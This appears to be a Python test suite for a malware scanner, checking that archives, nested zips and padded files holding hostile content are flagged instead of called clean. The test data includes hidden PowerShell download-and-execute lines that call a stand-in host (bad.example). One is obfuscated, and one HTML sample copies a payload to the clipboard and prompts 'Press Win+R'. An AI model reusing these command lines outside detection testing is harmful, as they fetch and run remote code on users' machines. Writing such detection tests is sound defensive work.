"""A scan that could not open everything must never be called clean."""
import io
import sys
import tarfile
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import formats  # noqa: E402
import insight  # noqa: E402
import malpeel  # noqa: E402

BAD = b'powershell -w hidden -enc aQBlAHgA; IEX (New-Object Net.WebClient).DownloadString("http://bad.example/a")'


def zipped(items):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in items:
            z.writestr(n, d)
    return b.getvalue()


DECOYS = [(f"d/{i}.txt", b"x") for i in range(5000)]


def test_bad_file_behind_decoys_is_opened():
    r = malpeel.analyze(zipped(DECOYS + [("last.ps1", BAD)]), "a.zip")
    assert any(c["name"].endswith("last.ps1") for c in r["contents"])
    assert r["score"] >= 30


def test_renamed_program_behind_decoys_is_opened():
    r = malpeel.analyze(zipped(DECOYS + [("holiday.png", b"MZ" + bytes(200))]), "a.zip")
    assert any(c["name"].endswith("holiday.png") for c in r["contents"])


def test_tar_decoys():
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as t:
        for n, d in DECOYS[:1500] + [("last.ps1", BAD)]:
            i = tarfile.TarInfo(n)
            i.size = len(d)
            t.addfile(i, io.BytesIO(d))
    r = malpeel.analyze(b.getvalue(), "a.tar")
    assert any(c["name"].endswith("last.ps1") for c in r["contents"])


def test_too_many_programs_is_not_clean():
    r = malpeel.analyze(zipped([(f"{i}.exe", b"MZ") for i in range(900)]), "a.zip")
    assert r["verdict"] != "NOTHING OBVIOUS" and r["missed"]


def test_deep_nesting_is_not_clean():
    d = BAD
    for i in range(7):
        d = zipped([("in.zip" if i else "a.ps1", d)])
    r = malpeel.analyze(d, "a.zip")
    assert r["verdict"] == "NOT FULLY CHECKED"
    t = insight.tldr(r)
    assert not t["safe"] and t["missed_text"]
    assert "Looks clean" not in malpeel.to_text(r)


def test_broken_zip_is_not_clean():
    d = zipped([("a.txt", b"hello" * 100)])
    assert malpeel.analyze(d[:-30], "a.zip")["verdict"] != "NOTHING OBVIOUS"


def test_ordinary_archives_stay_clean():
    for items in ([("a.txt", b"hi")], [(f"{i}.jpg", b"\xff\xd8\xff") for i in range(2000)]):
        assert malpeel.analyze(zipped(items), "a.zip")["verdict"] == "NOTHING OBVIOUS"


def test_first_puts_programs_first():
    order, left = formats.first(["a.txt", "b.exe", "c.pdf", "d.exe ."], 2)
    assert set(order) == {1, 3} and left == 1


def test_bad_page_behind_padding():
    bad = b'<script>navigator.clipboard.writeText("powershell -w hidden iwr http://bad.example.com/a|iex")</script>Press Win+R'
    for pad in (b"<p>hello world hello</p>\n" * 80_000, b"\x01\x02\x03\x04" * 50_000):
        assert malpeel.analyze(pad + bad, "a.html")["score"] >= 30


def test_scrambled_line_behind_padding():
    bad = b"\nIEX (New-Object Net.WebClient).('Down'+'load'+'String').Invoke('ht'+'tp://bad.example/a')\n"
    pad = b"".join(b"# note %d for the reader of this file\n" % i for i in range(120_000))
    r = malpeel.analyze(pad + bad + pad, "a.ps1")
    assert any("DownloadString" in x.get("source", "") or x["score"] >= 30 for x in r["layers"]) and r["score"] >= 30


def test_nested_archives_open_deeper():
    d = BAD
    for i in range(5):
        d = zipped([("in.zip" if i else "a.ps1", d)])
    assert malpeel.analyze(d, "a.zip")["score"] >= 30


def test_archive_that_multiplies_stops():
    d = b"x"
    for i in range(5):
        d = zipped([(f"{k}.zip" if i else f"{k}.exe", d) for k in range(40)])
    r = malpeel.analyze(d, "a.zip")
    assert r["missed"] and r["verdict"] != "NOTHING OBVIOUS"
